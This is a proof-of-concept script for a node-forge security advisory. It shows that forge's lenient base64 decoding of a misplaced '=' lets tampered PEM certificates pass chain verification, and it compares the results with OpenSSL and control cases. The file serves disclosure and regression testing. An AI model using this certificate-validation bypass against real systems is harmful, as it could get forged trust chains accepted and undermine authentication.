// Security Advisory PoC
//
// https://github.com/digitalbazaar/forge/security/advisories/GHSA-q5xr-2c22-5qfr
//
// Stephan Lipp (@sphl, Ada Logics), found with Anthropic's Claude
//
// Regression tests: tests/unit/util.js ("should reject misplaced "=" in base64").
//
// Run: node tests/pocs/ghsa-q5xr-2c22-5qfr.js .

// usage: node poc.cjs FORGE_DIR
// Loads the fixed PEM texts in inputs.json. Makes no keys, signs nothing, edits nothing; stops at the wrong accept.
const dir = process.argv[2], forge = require(require('path').resolve(dir)), crypto = require('crypto'), pki = forge.pki;
const I = require(__dirname + '/ghsa-q5xr-2c22-5qfr.json');
const why = e => 'refused: ' + (e.message || e.error);
const chain = (root, pems) => { try { return pki.verifyCertificateChain(pki.createCaStore([root]), pems.map(p => pki.certificateFromPem(p))); } catch (e) { return why(e); } };
const ossl = (root, p) => { try { return new crypto.X509Certificate(p).verify(new crypto.X509Certificate(root).publicKey); } catch (e) { return 'parse error'; } };
const body = p => p.replace(/-----[A-Z ]+-----|\s/g, '');
const edits = T => [...body(T.edited)].flatMap((c, i) => c === body(T.unedited)[i] ? [] : ['"' + body(T.unedited)[i] + '" -> "' + c + '" at DER offset ' + i * 3 / 4]).join(', ');

const parameters = p => { const c = pki.certificateFromPem(p); return 'RSA-' + c.publicKey.n.bitLength() + ', e = ' + c.publicKey.e.toString() + ', ' + pki.oids[c.signatureOid]; };
const genuine = [I.root, I.ca_flag.unedited, I.ca_flag.child, I.modulus.unedited, I.signature.root, I.signature.genuine];
console.log('all unedited test certificates:', [...new Set(genuine.map(parameters))].join(' | '));

// (1) end-entity certificate with explicit cA FALSE used as an issuer
const C = I.ca_flag;
console.log('(1) control, end-entity with explicit cA FALSE as issuer:', chain(I.root, [C.child, C.unedited]));
console.log('(1) control, same character -> "B":', chain(I.root, [C.child, C.ctl_other_char]));
console.log('(1) same certificate as issuer, char ' + edits(C) + ': forge', chain(I.root, [C.child, C.edited]), 'openssl', ossl(I.root, C.edited));

// (2) one character of an intermediate CA's ordinary PEM, "A" -> "="
const M = I.modulus, n0 = pki.certificateFromPem(M.unedited).publicKey.n;
const differs = p => { try { return !pki.certificateFromPem(p).publicKey.n.equals(n0); } catch (e) { return 'not parsed'; } };
console.log('(2) intermediate CA, char ' + edits(M) + ': forge', chain(I.root, [M.edited]), 'key differs', differs(M.edited), 'openssl', ossl(I.root, M.edited));
console.log('(2) controls: untouched forge', chain(I.root, [M.unedited]), 'openssl', ossl(I.root, M.unedited),
  '| char -> "B": forge', chain(I.root, [M.ctl_other_char]), 'openssl', ossl(I.root, M.ctl_other_char));

// (3) the decoder on its own
console.log('(3) decode64("=A==") code =', (() => { try { return forge.util.decode64('=A==').charCodeAt(0); } catch (e) { return 'refused'; } })());

// (4) "=" group inside the signature field; the signed content is unchanged
const S = I.signature, leaf = pki.certificateFromPem(S.genuine), list = pki.createCaStore([S.genuine]);
for (const k of ['genuine', 'edited', 'ctl_wrong_value', 'ctl_plain_octet']) {
  const r = {};
  try {
    const c = pki.certificateFromPem(S[k]);
    r.chain = chain(S.root, [S[k]]);
    r.serial = c.serialNumber === leaf.serialNumber;
    r.sameKey = c.publicKey.n.equals(leaf.publicKey.n);
    r.listed = list.hasCertificate(c);
  } catch (e) { r.parse = why(e); }
  r.node = ossl(S.root, S[k]);
  console.log('(4)', k, JSON.stringify(r));
}
